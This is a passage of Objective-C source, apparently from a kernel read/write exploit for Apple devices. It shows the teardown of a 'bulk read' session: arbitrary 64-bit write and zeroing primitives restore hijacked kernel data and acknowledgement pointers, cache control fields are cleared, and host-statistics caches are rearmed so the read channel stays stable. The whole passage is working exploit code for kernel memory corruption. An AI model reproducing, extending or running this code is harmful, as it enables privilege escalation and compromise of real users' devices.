            directRestore = [self write64MaxAtAddress:
                _bulk.control + 0x18
                                               value:_bulk.originalData
                                               error:&directError];
        }
        _bulk.active = NO;
        _bulk.ackReady = NO;
        _bulk.pointerUncertain = NO;
        _bulk.ackPointerUncertain = NO;
        [self selectRuntimePrimitives];
        if (!directRestore) {
            return [self fail:[NSString stringWithFormat:
                @"bulk partial-session restore failed: %@",
                directError.localizedDescription ?: @"unknown"]
                         code:86 error:error];
        }
        return YES;
    }

    BOOL result = [self performBulkReadSessionTeardownWithError:error];
    if (!result) {
        // Even when an ordered restore step failed, stop routing reads
        // through the half torn down cache.
        _bulk.active = NO;
        _bulk.ackReady = NO;
    }
    [self selectRuntimePrimitives];
    return result;
}

- (BOOL)performBulkReadSessionTeardownWithError:(NSError **)error {
    if (!_bulk.active) return YES;

    NSError *restoreError = nil;
    BOOL restored = [self setBulkReadDataPointer:_bulk.originalData
                                      forceExact:_bulk.pointerUncertain
                                           error:&restoreError];
    if (!restored) {
        return [self fail:[NSString stringWithFormat:
            @"bulk data-pointer restore failed: %@",
            restoreError.localizedDescription ?: @"unknown"]
                         code:86 error:error];
    }

    BOOL ackRestored = YES;
    KRWModelLoadResult *ackRestoreZero = nil;
    KRWModelLoadResult *ackRestoreMax = nil;
    if (_bulk.ackPointerUncertain ||
        _bulk.ackCurrentData != _bulk.ackOriginalData) {
        const BOOL monotonic = !_bulk.ackPointerUncertain &&
            _bulk.ackOriginalData > _bulk.ackCurrentData;
        _bulk.ackPointerUncertain = YES;
        if (monotonic) {
            ackRestored = [self write64MaxAtAddress:
                _bulk.ackControl + 0x18
                                                value:_bulk.ackOriginalData
                                           loadResult:&ackRestoreMax
                                                error:&restoreError];
            if (ackRestored && _target.zeroMapCount == 2) {
                // This cache cannot acknowledge its own pointer. Only H18's
                // asynchronous carrier needs the measured visibility bound.
                usleep(1200 * 1000);
            }
        } else if (BulkUsesComposedExactWrite(&_target) &&
                   _target.zeroMapCount == 1) {
            ackRestored = [self composedWrite64AtAddress:
                _bulk.ackControl + 0x18
                                                   value:_bulk.ackOriginalData
                                          zeroLoadResult:&ackRestoreZero
                                           maxLoadResult:&ackRestoreMax
                                                   error:&restoreError];
        } else {
            ackRestored = [self write64ExactAtAddress:_bulk.ackControl + 0x18
                                           value:_bulk.ackOriginalData
                                           error:&restoreError];
        }
        if (ackRestored) {
            _bulk.ackCurrentData = _bulk.ackOriginalData;
            _bulk.ackPointerUncertain = NO;
            [self releaseObservedLoadResult:ackRestoreZero];
            [self releaseObservedLoadResult:ackRestoreMax];
        }
    }
    if (!ackRestored) {
        return [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement-pointer restore failed: %@",
            restoreError.localizedDescription ?: @"unknown"]
                         code:86 error:error];
    }

    kern_return_t hostReturn = KERN_FAILURE;
    mach_msg_type_number_t hostCount = 0;
    KRWModelLoadResult *ackCurrentResult = nil;
    KRWModelLoadResult *ackLastResult = nil;
    NSError *ackCurrentError = nil;
    NSError *ackLastError = nil;
    BOOL resetAckCurrent = [self zero64AtAddress:_bulk.ackControl + 8
                                      loadResult:&ackCurrentResult
                                           error:&ackCurrentError];
    BOOL resetAckLast = resetAckCurrent &&
        [self zero64AtAddress:_bulk.ackControl
                   loadResult:&ackLastResult error:&ackLastError];
    if (!resetAckLast) {
        NSError *cause = ackCurrentError ?: ackLastError;
        return [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement-cache rearm failed: %@",
            cause.localizedDescription ?: @"unknown"]
                         code:86 error:error];
    }
    NSData *ackRearmed = BulkHostStatisticsCacheCopy(
        _target.bulkReadAckFlavor, _target.bulkReadAckCount, 1,
        &hostReturn, &hostCount);
    if (!ackRearmed ||
        ackRearmed.length !=
            (size_t)_target.bulkReadAckCount * sizeof(uint32_t)) {
        return [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement-cache refresh failed kr=0x%x count=%u",
            hostReturn, hostCount] code:86 error:error];
    }
    [self releaseObservedLoadResult:ackCurrentResult];
    [self releaseObservedLoadResult:ackLastResult];

    KRWModelLoadResult *currentResult = nil;
    KRWModelLoadResult *lastResult = nil;
    NSError *currentError = nil;
    NSError *lastError = nil;
    BOOL resetCurrent = [self zero64AtAddress:_bulk.control + 8
                                   loadResult:&currentResult
                                        error:&currentError];
    BOOL resetLast = resetCurrent &&
        [self zero64AtAddress:_bulk.control
                   loadResult:&lastResult error:&lastError];
    if (!resetLast) {
        NSError *cause = currentError ?: lastError;
        return [self fail:[NSString stringWithFormat:
            @"bulk primary-cache rearm failed: %@",
            cause.localizedDescription ?: @"unknown"]
                         code:86 error:error];
    }
    NSData *rearmed = BulkHostStatisticsCacheCopy(
        _target.bulkReadFlavor, _target.bulkReadCount, 1,
        &hostReturn, &hostCount);
    size_t windowSize =
        (size_t)_target.bulkReadCount * sizeof(uint32_t);
    if (!rearmed || rearmed.length != windowSize) {
        return [self fail:[NSString stringWithFormat:
            @"bulk primary-cache refresh failed kr=0x%x count=%u",
            hostReturn, hostCount] code:86 error:error];
    }
    [self releaseObservedLoadResult:currentResult];
    [self releaseObservedLoadResult:lastResult];

    memset(&_bulk, 0, sizeof(_bulk));
    return YES;
}

@end
